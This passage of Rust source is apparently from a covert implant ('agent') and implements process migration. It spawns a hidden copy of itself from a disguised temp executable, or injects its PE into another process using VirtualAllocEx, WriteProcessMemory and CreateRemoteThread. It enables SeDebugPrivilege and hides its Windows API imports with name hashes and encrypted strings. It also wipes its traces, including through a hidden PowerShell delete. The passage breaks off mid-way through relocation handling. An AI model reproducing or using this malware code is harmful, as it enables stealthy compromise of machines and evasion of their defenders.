// src/agent/migrate.rs
//
// Process migration: move the agent's runtime into another process.
//
// Two strategies:
// 1. spawn_migrate - spawn a sacrificial process, inject agent, exit self
// 2. inject_migrate - inject into an existing PID
//
// Both read the current binary's config from the embedded blob, generate
// a bootstrap that manually maps the PE into the target, and transfer
// execution. The old process self-destructs after confirming the new
// instance has connected.

use std::fs;
use crate::strcrypt_rt;
use strcrypt::aes_str;

/// Read the current agent binary from disk.
/// Falls back to reading /proc/self/exe on Linux.
pub fn read_self() -> Result<Vec<u8>, String> {
    let exe = std::env::current_exe().map_err(|e| format!("{}: {}", aes_str!("current_exe"), e))?;
    fs::read(&exe).map_err(|e| format!("{} ({}): {}", aes_str!("Read self"), exe.display(), e))
}

// ── Windows Implementation ─────────────────────────────────────────────

#[cfg(target_os = "windows")]
pub mod windows {
    use super::*;
    use std::ffi::{c_void, CString};
    use std::ptr;
    use std::mem;
    use rand::RngCore;

    /// Generate a cryptographically random temp filename to prevent prediction
    fn random_temp_name(prefix: &str, ext: &str) -> String {
        let mut buf = [0u8; 16];
        rand::rngs::OsRng.fill_bytes(&mut buf);
        format!("{}{}.{}", prefix, hex::encode(buf), ext)
    }

    /// RAII guard that securely deletes a temp file on drop (even on panic/error).
    /// Records the file's unique identity at creation to detect symlink replacement.
    struct TempFileGuard {
        path: std::path::PathBuf,
        /// File identity recorded at creation (device + inode on Linux, file index on Windows).
        /// Compared at drop time to ensure the file hasn't been swapped for a symlink.
        #[cfg(target_os = "windows")]
        file_index: u64,
        #[cfg(not(target_os = "windows"))]
        inode: u64,
    }
    impl TempFileGuard {
        fn new(path: std::path::PathBuf) -> Self {
            #[cfg(target_os = "windows")]
            {
                // Get the file's unique index for later identity verification.
                let file_index = Self::get_file_index(&path).unwrap_or(0);
                Self { path, file_index }
            }
            #[cfg(not(target_os = "windows"))]
            {
                use std::os::unix::fs::MetadataExt;
                let inode = fs::metadata(&path).map(|m| m.ino()).unwrap_or(0);
                Self { path, inode }
            }
        }

        #[cfg(target_os = "windows")]
        fn get_file_index(path: &std::path::PathBuf) -> Option<u64> {
            use std::os::windows::io::AsRawHandle;

            #[repr(C)]
            struct ByHandleFileInformation {
                dw_file_attributes: u32,
                _ft_creation_time: [u32; 2],
                _ft_last_access_time: [u32; 2],
                _ft_last_write_time: [u32; 2],
                dw_volume_serial_number: u32,
                n_file_size_high: u32,
                n_file_size_low: u32,
                n_number_of_links: u32,
                n_file_index_high: u32,
                n_file_index_low: u32,
            }

            /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
            unsafe fn GetFileInformationByHandle( h: *mut std::ffi::c_void, info: *mut ByHandleFileInformation, ) -> i32 {
                type F = unsafe extern "system" fn(*mut std::ffi::c_void, *mut ByHandleFileInformation) -> i32;
                static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
                let p = *P.get_or_init(||
                    crate::agent::injection::win_resolve::resolve_ptr(
                        b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetFileInformationByHandle")));
                // resolve_ptr returns 0 when the export (or its forwarder chain)
                // cannot be resolved - never transmute+call that (instant AV).
                if p == 0 { return 0; }

                let f: F = unsafe { std::mem::transmute(p) };
                unsafe { f(h, info) }
            }

            let f = std::fs::File::open(path).ok()?;
            unsafe {
                let mut info: ByHandleFileInformation = std::mem::zeroed();
                if GetFileInformationByHandle(f.as_raw_handle() as *mut _, &mut info) != 0 {
                    // Combine high and low file index into a single u64.
                    // This is unique per-volume and identifies the actual file
                    // (inode equivalent). Using file SIZE would allow an attacker
                    // to swap in a same-size symlink target undetected.
                    Some(((info.n_file_index_high as u64) << 32) | info.n_file_index_low as u64)
                } else {
                    None
                }
            }
        }
    }
    impl Drop for TempFileGuard {
        fn drop(&mut self) {
            // Reopen the file for writing. Verify identity hasn't changed (symlink swap).
            // NOTE: We intentionally do NOT hold a write handle during the PE's lifetime
            // because Windows prohibits CreateProcessA on files with active write handles
            // (ERROR_SHARING_VIOLATION). The TOCTOU window between file creation and
            // this drop() is mitigated by identity verification below.
            #[cfg(target_os = "windows")]
            {
                if let Some(current_index) = Self::get_file_index(&self.path) {
                    if current_index != self.file_index && self.file_index != 0 {
                        // File identity changed - possible symlink replacement. Don't overwrite.
                        let _ = fs::remove_file(&self.path);
                        return;
                    }
                }
            }
            #[cfg(not(target_os = "windows"))]
            {
                use std::os::unix::fs::MetadataExt;
                if let Ok(meta) = fs::symlink_metadata(&self.path) {
                    if meta.file_type().is_symlink() {
                        // Symlink detected - don't follow it
                        let _ = fs::remove_file(&self.path);
                        return;
                    }
                    if meta.ino() != self.inode && self.inode != 0 {
                        let _ = fs::remove_file(&self.path);
                        return;
                    }
                }
            }

            // Retry opening the file for zeroing with exponential backoff.
            // On Windows, the file may still be locked by the loader for several
            // seconds after CreateProcessA returns. Without retries, the secure
            // wipe silently fails and the unencrypted PE stays on disk permanently.
            let mut wipe_ok = false;
            for attempt in 0..6 {
                if attempt > 0 {
                    std::thread::sleep(std::time::Duration::from_millis(500 * (1 << attempt)));
                }
                if let Ok(mut f) = std::fs::OpenOptions::new().write(true).open(&self.path) {
                    use std::io::Write;
                    let size = f.metadata().map(|m| m.len() as usize).unwrap_or(0);
                    let zero_buf = [0u8; 8192];
                    let mut remaining = size;
                    while remaining > 0 {
                        let to_write = remaining.min(zero_buf.len());
                        if f.write_all(&zero_buf[..to_write]).is_err() { break; }
                        remaining -= to_write;
                    }
                    let _ = f.flush();
                    drop(f);
                    wipe_ok = true;
                    break;
                }
            }
            // Always attempt deletion even if wipe failed
            let _ = fs::remove_file(&self.path);
            if !wipe_ok {
                // Last resort: schedule deletion on next reboot (Windows)
                #[cfg(target_os = "windows")]
                {
                    // MoveFileExW with MOVEFILE_DELAY_UNTIL_REBOOT could be used here
                    // but requires elevated privileges. The file deletion above
                    // will succeed if the process has exited by now.
                }
            }
        }
    }

    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CreateProcessA( app: *const i8, cmd: *mut i8, proc_attr: *mut c_void, thread_attr: *mut c_void, inherit: i32, flags: u32, env: *mut c_void, dir: *mut c_void, si: *mut STARTUPINFOA, pi: *mut PROCESS_INFORMATION, ) -> i32 {
        type F = unsafe extern "system" fn(*const i8, *mut i8, *mut c_void, *mut c_void, i32, u32, *mut c_void, *mut c_void, *mut STARTUPINFOA, *mut PROCESS_INFORMATION) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateProcessA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(app, cmd, proc_attr, thread_attr, inherit, flags, env, dir, si, pi) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualAllocEx(proc: *mut c_void, addr: *mut c_void, size: usize, at: u32, prot: u32) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void, *mut c_void, usize, u32, u32) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualAllocEx")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(proc, addr, size, at, prot) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn WriteProcessMemory(proc: *mut c_void, addr: *mut c_void, buf: *const c_void, size: usize, written: *mut usize) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, *mut c_void, *const c_void, usize, *mut usize) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"WriteProcessMemory")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(proc, addr, buf, size, written) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn ReadProcessMemory(proc: *mut c_void, addr: *const c_void, buf: *mut c_void, size: usize, read: *mut usize) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, *const c_void, *mut c_void, usize, *mut usize) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"ReadProcessMemory")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(proc, addr, buf, size, read) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualProtectEx(proc: *mut c_void, addr: *mut c_void, size: usize, new: u32, old: *mut u32) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, *mut c_void, usize, u32, *mut u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualProtectEx")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(proc, addr, size, new, old) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CreateRemoteThread(proc: *mut c_void, attr: *mut c_void, stack: usize, start: *const c_void, param: *mut c_void, flags: u32, tid: *mut u32) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void, *mut c_void, usize, *const c_void, *mut c_void, u32, *mut u32) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateRemoteThread")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(proc, attr, stack, start, param, flags, tid) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CloseHandle(h: *mut c_void) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CloseHandle")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(h) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn ResumeThread(h: *mut c_void) -> u32 {
        type F = unsafe extern "system" fn(*mut c_void) -> u32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"ResumeThread")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return u32::MAX; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(h) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetLastError() -> u32 {
        type F = unsafe extern "system" fn() -> u32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetLastError")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f() }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn WaitForSingleObject(h: *mut c_void, ms: u32) -> u32 {
        type F = unsafe extern "system" fn(*mut c_void, u32) -> u32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"WaitForSingleObject")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return u32::MAX; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(h, ms) }
    }

    /// Enable the configured debug privilege (ffi_windows.se_debug_name,
    /// default SE_DEBUG_NAME "SeDebugPrivilege") on the current process
    /// token. Migration into processes owned by other users/SYSTEM needs
    /// it. Best-effort: callers proceed without it when the token does not
    /// hold the privilege. The same OpenProcessToken/LookupPrivilegeValue/
    /// AdjustTokenPrivileges sequence as the scripting engine's
    /// internal_enable_privilege (src/agent/scripting/process.rs), resolved
    /// lazily by name hash for import-table hygiene.
    unsafe fn enable_debug_privilege() -> Result<(), String> {
        // OS-fixed (winnt.h), not mirrored by the typed FFI config.
        const TOKEN_ADJUST_PRIVILEGES: u32 = 0x0020;
        const SE_PRIVILEGE_ENABLED: u32 = 0x0000_0002;

        #[repr(C)]
        struct Luid { low: u32, high: i32 }
        #[repr(C)]
        struct LuidAndAttribs { luid: Luid, attrs: u32 }
        #[repr(C)]
        struct TokenPrivileges { count: u32, privileges: [LuidAndAttribs; 1] }

        macro_rules! advapi {
            ($name:literal, $ty:ty) => {{
                let p = crate::agent::injection::win_resolve::resolve_ptr(
                    b"advapi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32($name));
                // resolve_ptr returns 0 when the export (or its forwarder
                // chain) cannot be resolved - never transmute+call that
                // (instant AV).
                if p == 0 {
                    None
                } else {
                    let f: $ty = unsafe { std::mem::transmute(p) };
                    Some(f)
                }
            }};
        }
        type OpenProcessTokenFn = unsafe extern "system" fn(*mut c_void, u32, *mut *mut c_void) -> i32;
        type LookupPrivilegeValueAFn = unsafe extern "system" fn(*const i8, *const i8, *mut Luid) -> i32;
        type AdjustTokenPrivilegesFn = unsafe extern "system" fn(
            *mut c_void, i32, *const TokenPrivileges, u32, *mut TokenPrivileges, *mut u32) -> i32;
        let open_process_token = advapi!(b"OpenProcessToken", OpenProcessTokenFn)
            .ok_or_else(|| aes_str!("OpenProcessToken unresolved"))?;
        let lookup_privilege_value = advapi!(b"LookupPrivilegeValueA", LookupPrivilegeValueAFn)
            .ok_or_else(|| aes_str!("LookupPrivilegeValueA unresolved"))?;
        let adjust_token_privileges = advapi!(b"AdjustTokenPrivileges", AdjustTokenPrivilegesFn)
            .ok_or_else(|| aes_str!("AdjustTokenPrivileges unresolved"))?;

        // GetCurrentProcess() returns a pseudo-handle; resolved lazily like
        // the rest (kernel32).
        type GetCurrentProcessFn = unsafe extern "system" fn() -> *mut c_void;
        let get_current_process = {
            let p = crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetCurrentProcess"));
            // Same zero-resolve guard: no transmute+call of address 0.
            if p == 0 {
                return Err(aes_str!("GetCurrentProcess unresolved"));
            }
            let f: GetCurrentProcessFn = unsafe { std::mem::transmute(p) };
            f
        };

        let name = CString::new(crate::config::config().ffi_windows.se_debug_name.as_str())
            .map_err(|_| aes_str!("invalid privilege name in config"))?;
        let mut h_tok: *mut c_void = ptr::null_mut();
        if open_process_token(
            get_current_process(),
            TOKEN_ADJUST_PRIVILEGES | crate::config::config().ffi_windows.token_query,
            &mut h_tok,
        ) == 0 {
            return Err(format!("{}: {}", aes_str!("OpenProcessToken failed"), GetLastError()));
        }
        let mut luid = Luid { low: 0, high: 0 };
        if lookup_privilege_value(ptr::null(), name.as_ptr(), &mut luid) == 0 {
            CloseHandle(h_tok);
            return Err(format!("{}: {}", aes_str!("LookupPrivilegeValue failed"), GetLastError()));
        }
        let tp = TokenPrivileges {
            count: 1,
            privileges: [LuidAndAttribs { luid, attrs: SE_PRIVILEGE_ENABLED }],
        };
        let ok = adjust_token_privileges(
            h_tok, 0, &tp, 0, ptr::null_mut(), ptr::null_mut());
        CloseHandle(h_tok);
        if ok != 0 {
            Ok(())
        } else {
            Err(format!("{}: {}", aes_str!("AdjustTokenPrivileges failed"), GetLastError()))
        }
    }

    #[repr(C)]
    struct STARTUPINFOA {
        cb: u32, _pad: [u8; 64],
    }

    #[repr(C)]
    struct PROCESS_INFORMATION {
        h_process: *mut c_void,
        h_thread: *mut c_void,
        dw_process_id: u32,
        dw_thread_id: u32,
    }

    // MEM_* / PAGE_* / PROCESS_ALL_ACCESS are read from
    // config().ffi_windows at runtime (values mirror winnt.h).

    /// Spawn the agent as a new hidden process.
    ///
    /// Writes PE to a temp file, spawns it directly via CreateProcess (hidden window),
    /// waits for the process to initialize, then securely deletes the temp file.
    ///
    /// NOTE: This touches disk. A stealthier approach would use process hollowing
    /// or reflective injection, but this is reliable across all PE types.
    pub unsafe fn spawn_migrate(binary_path: &str, pe_bytes: &[u8]) -> Result<String, String> {
        let _ = binary_path; // unused - we spawn the PE directly, not a host process

        // Best-effort: the configured debug privilege (SeDebugPrivilege by
        // default) lets the spawned/migration path interact with processes
        // owned by other users; failure here is not fatal.
        let _ = enable_debug_privilege();

        let temp_dir = std::env::temp_dir();
        let temp_name = random_temp_name(&aes_str!("svc_"), &aes_str!("exe"));
        let temp_path = temp_dir.join(&temp_name);
        fs::write(&temp_path, pe_bytes).map_err(|e| format!("{}: {}", aes_str!("Write temp"), e))?;

        // RAII guard: securely overwrites and deletes the temp file on drop.
        // Only effective if CreateProcessA FAILS - if it succeeds, the new
        // agent process locks the file and Windows prohibits write access.
        let mut guard = TempFileGuard::new(temp_path.clone());

        let app = CString::new(temp_path.to_string_lossy().as_ref()).map_err(|_| aes_str!("Invalid path"))?;
        let mut si: STARTUPINFOA = mem::zeroed();
        si.cb = mem::size_of::<STARTUPINFOA>() as u32;
        let mut pi: PROCESS_INFORMATION = mem::zeroed();

        // CREATE_NO_WINDOW (0x08000000) hides the console.
        // OS-fixed (winnt.h), not mirrored by the typed FFI config.
        const CREATE_NO_WINDOW: u32 = 0x08000000;
        if CreateProcessA(
            app.as_ptr(), ptr::null_mut(), ptr::null_mut(), ptr::null_mut(),
            0, CREATE_NO_WINDOW, ptr::null_mut(), ptr::null_mut(), &mut si, &mut pi,
        ) == 0 {
            // guard drops here -> securely deletes (file isn't locked)
            return Err(format!("{}: {}", aes_str!("CreateProcess failed"), GetLastError()));
        }

        let pid = pi.dw_process_id;

        // Wait for the new process to load the PE image from disk. The
        // timeout is ffi_windows.infinite (default 3000 ms - bounded, so a
        // failed spawn cannot hang this process forever). WAIT_OBJECT_0
        // here means the process already EXITED: the image never loaded,
        // the temp file lock is released, and dropping the guard below
        // wipes it - report the failed spawn instead of claiming success.
        let ffi = &crate::config::config().ffi_windows;
        let wait_res = WaitForSingleObject(pi.h_process, ffi.infinite);
        if wait_res == ffi.wait_object_0 {
            CloseHandle(pi.h_thread);
            CloseHandle(pi.h_process);
            return Err(aes_str!("spawned process exited during image load").to_string());
        }
        std::thread::sleep(std::time::Duration::from_secs(2));

        CloseHandle(pi.h_thread);
        CloseHandle(pi.h_process);

        // The new agent process is running indefinitely from the temp file.
        // Windows locks running executables - TempFileGuard's wipe will fail.
        // Instead of silently leaving the payload on disk, schedule deletion
        // for the next reboot. The new agent's own self_destruct() will also
        // attempt cleanup when it eventually exits.
        //
        // Disable the guard's wipe (which would fail anyway) and use
        // MoveFileExW to schedule reboot deletion.
        #[cfg(target_os = "windows")]
        {
            /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
            unsafe fn MoveFileExW(src: *const u16, dst: *const u16, flags: u32) -> i32 {
                type F = unsafe extern "system" fn(*const u16, *const u16, u32) -> i32;
                static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
                let p = *P.get_or_init(||
                    crate::agent::injection::win_resolve::resolve_ptr(
                        b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"MoveFileExW")));
                // resolve_ptr returns 0 when the export (or its forwarder chain)
                // cannot be resolved - never transmute+call that (instant AV).
                if p == 0 { return 0; }

                let f: F = unsafe { std::mem::transmute(p) };
                unsafe { f(src, dst, flags) }
            }
            // OS-fixed (winnt.h), not mirrored by the typed FFI config.
            const MOVEFILE_DELAY_UNTIL_REBOOT: u32 = 0x4;
            let wide_path: Vec<u16> = temp_path.to_string_lossy()
                .encode_utf16()
                .chain(std::iter::once(0))
                .collect();
            let scheduled = MoveFileExW(wide_path.as_ptr(), std::ptr::null(), MOVEFILE_DELAY_UNTIL_REBOOT);

            if scheduled == 0 {
                // MoveFileExW failed - likely running as unprivileged user (requires
                // admin to write PendingFileRenameOperations). Fall back to a deferred
                // PowerShell delete. The file is locked now but the shell command will
                // retry until the process exits or reboot.
                let path_escaped = temp_path.to_string_lossy().replace('\'', "''");
                let ps_cmd = format!(
                    "{} '{}' {}",
                    aes_str!("Start-Sleep -Seconds 60; for ($i=0; $i -lt 10; $i++) { try { Remove-Item -Path"),
                    path_escaped,
                    aes_str!("-Force -ErrorAction Stop; break } catch { Start-Sleep -Seconds 30 } }")
                );
                let _ = std::process::Command::new(aes_str!("powershell"))
                    .args([aes_str!("-NoProfile"), aes_str!("-WindowStyle"), aes_str!("Hidden"), aes_str!("-Command"), ps_cmd])
                    .spawn();
            }
        }

        // Prevent the guard from trying to wipe the locked file
        // (it would fail and leave misleading retry-backoff delays)
        std::mem::forget(guard);

        Ok(format!("{} {}", aes_str!("Spawned new process PID"), pid))
    }

    /// Inject the agent PE into an existing process.
    pub unsafe fn inject_migrate(pid: u32, pe_bytes: &[u8]) -> Result<String, String> {
        // Best-effort: opening a process owned by another user/SYSTEM with
        // PROCESS_ALL_ACCESS needs the configured debug privilege.
        let _ = enable_debug_privilege();

        /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
        unsafe fn OpenProcess(access: u32, inherit: i32, pid: u32) -> *mut c_void {
            type F = unsafe extern "system" fn(u32, i32, u32) -> *mut c_void;
            static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p = *P.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
                    b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"OpenProcess")));
            // resolve_ptr returns 0 when the export (or its forwarder chain)
            // cannot be resolved - never transmute+call that (instant AV).
            if p == 0 { return std::ptr::null_mut(); }

            let f: F = unsafe { std::mem::transmute(p) };
            unsafe { f(access, inherit, pid) }
        }

        let h_process = OpenProcess(
            crate::config::config().ffi_windows.process_all_access, 0, pid);
        if h_process.is_null() {
            return Err(format!("{}({}) {}: {}", aes_str!("OpenProcess"), pid, aes_str!("failed"), GetLastError()));
        }

        let result = inject_pe_into_process(h_process, pe_bytes);
        CloseHandle(h_process);
        result.map(|_| format!("{} {}", aes_str!("Migrated into PID"), pid))
    }

    /// Inject into an existing process via remote PE mapping.
    ///
    /// Maps the agent PE directly into the target process's memory space
    /// and executes it via CreateRemoteThread - no disk writes, no WinExec,
    /// no temp files. This is a standard reflective-injection technique.
    ///
    /// Steps:
    /// 1. Parse our PE headers
    /// 2. VirtualAllocEx in the target at the preferred base (or relocated)
    /// 3. Write PE sections into the remote allocation
    /// 4. Apply base relocations if the allocation base differs from preferred
    /// 5. Resolve IAT (system DLLs share the same base across processes)
    /// 6. CreateRemoteThread at the PE entry point
    unsafe fn inject_pe_into_process(h_process: *mut c_void, pe_bytes: &[u8]) -> Result<(), String> {
        // Little-endian reads that fail as handled errors instead of the
        // slice-index/try_into().unwrap() panics this parser used to have;
        // this runs on a task thread where a panic takes the agent down.
        fn rd<const N: usize>(buf: &[u8], off: usize) -> Result<[u8; N], String> {
            buf.get(off..off + N)
                .map(|s| { let mut a = [0u8; N]; a.copy_from_slice(s); a })
                .ok_or_else(|| aes_str!("PE parse: read out of bounds"))
        }
        fn rd_u16(buf: &[u8], off: usize) -> Result<u16, String> { Ok(u16::from_le_bytes(rd(buf, off)?)) }
        fn rd_u32(buf: &[u8], off: usize) -> Result<u32, String> { Ok(u32::from_le_bytes(rd(buf, off)?)) }
        fn rd_u64(buf: &[u8], off: usize) -> Result<u64, String> { Ok(u64::from_le_bytes(rd(buf, off)?)) }
        /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
        unsafe fn LoadLibraryA(name: *const i8) -> *mut c_void {
            type F = unsafe extern "system" fn(*const i8) -> *mut c_void;
            static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p = *P.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
                    b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"LoadLibraryA")));
            // resolve_ptr returns 0 when the export (or its forwarder chain)
            // cannot be resolved - never transmute+call that (instant AV).
            if p == 0 { return std::ptr::null_mut(); }

            let f: F = unsafe { std::mem::transmute(p) };
            unsafe { f(name) }
        }
        /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
        unsafe fn GetProcAddress(module: *mut c_void, name: *const i8) -> *mut c_void {
            type F = unsafe extern "system" fn(*mut c_void, *const i8) -> *mut c_void;
            static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p = *P.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
                    b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetProcAddress")));
            // resolve_ptr returns 0 when the export (or its forwarder chain)
            // cannot be resolved - never transmute+call that (instant AV).
            if p == 0 { return std::ptr::null_mut(); }

            let f: F = unsafe { std::mem::transmute(p) };
            unsafe { f(module, name) }
        }

        // Win32 allocation/protection flags from the typed FFI config
        // (defaults match winnt.h). Fetched once per call.
        let ffi = &crate::config::config().ffi_windows;

        if pe_bytes.len() < 0x40 { return Err(aes_str!("PE too small")); }

        // Parse DOS/NT headers
        let dos_magic = u16::from_le_bytes([pe_bytes[0], pe_bytes[1]]);
        if dos_magic != 0x5A4D { return Err(aes_str!("Invalid DOS header")); }
        let e_lfanew = rd_u32(pe_bytes, 0x3C)? as usize;
        if e_lfanew + 0x108 > pe_bytes.len() { return Err(aes_str!("NT header out of bounds")); }

        let nt_sig = rd_u32(pe_bytes, e_lfanew)?;
        if nt_sig != ffi.image_nt_signature { return Err(aes_str!("Invalid PE signature")); }

        // File header
        let fh = e_lfanew + 4;
        let num_sections = rd_u16(pe_bytes, fh+2)? as usize;
        let opt_size = rd_u16(pe_bytes, fh+16)? as usize;
        let oh = fh + 20; // optional header

        let image_base = rd_u64(pe_bytes, oh+24)?;
        let size_of_image = rd_u32(pe_bytes, oh+56)? as usize;
        let entry_rva = rd_u32(pe_bytes, oh+16)? as usize;
        let size_of_headers = rd_u32(pe_bytes, oh+60)? as usize;

        // Try preferred base, fall back to any address
        let mut remote_base = VirtualAllocEx(
            h_process, image_base as *mut c_void,
            size_of_image, ffi.mem_commit | ffi.mem_reserve, ffi.page_readwrite
        );
        if remote_base.is_null() {
            remote_base = VirtualAllocEx(
                h_process, ptr::null_mut(),
                size_of_image, ffi.mem_commit | ffi.mem_reserve, ffi.page_readwrite
            );
        }
        if remote_base.is_null() {
            return Err(format!("{}: {}", aes_str!("VirtualAllocEx failed"), GetLastError()));
        }

        let delta = remote_base as i64 - image_base as i64;

        // Write PE headers
        let mut written = 0usize;
        WriteProcessMemory(h_process, remote_base, pe_bytes.as_ptr() as *const c_void,
            size_of_headers.min(pe_bytes.len()), &mut written);

        // Write sections
        let sections_off = oh + opt_size;
        for i in 0..num_sections {
            let s = sections_off + i * 40;
            if s + 40 > pe_bytes.len() { break; }
            let virt_addr = rd_u32(pe_bytes, s+12)? as usize;
            let raw_size = rd_u32(pe_bytes, s+16)? as usize;
            let raw_ptr = rd_u32(pe_bytes, s+20)? as usize;
            if raw_size == 0 || raw_ptr == 0 { continue; }
            let end = (raw_ptr + raw_size).min(pe_bytes.len());
            if raw_ptr >= pe_bytes.len() { continue; }

            let dest = (remote_base as usize + virt_addr) as *mut c_void;
            WriteProcessMemory(h_process, dest,
                pe_bytes[raw_ptr..end].as_ptr() as *const c_void, end - raw_ptr, &mut written);
        }

        // Read the remote image back for patching (relocations + IAT).
        // We do both in a single read-modify-write cycle.
        let mut image_copy = vec![0u8; size_of_image];
        ReadProcessMemory(h_process, remote_base, image_copy.as_mut_ptr() as *mut c_void,
            size_of_image, &mut written);

        // Apply base relocations if we didn't get the preferred base
        if delta != 0 {
            let reloc_rva = rd_u32(pe_bytes, oh+152)? as usize;
            let reloc_size = rd_u32(pe_bytes, oh+156)? as usize;
            if reloc_rva != 0 && reloc_size != 0 {
                let mut offset = reloc_rva;
                while offset < reloc_rva + reloc_size {
                    if offset + 8 > image_copy.len() { break; }
                    let page_rva = rd_u32(&image_copy, offset)? as usize;
                    let block_sz = rd_u32(&image_copy, offset+4)? as usize;
                    if block_sz < 8 { break; }

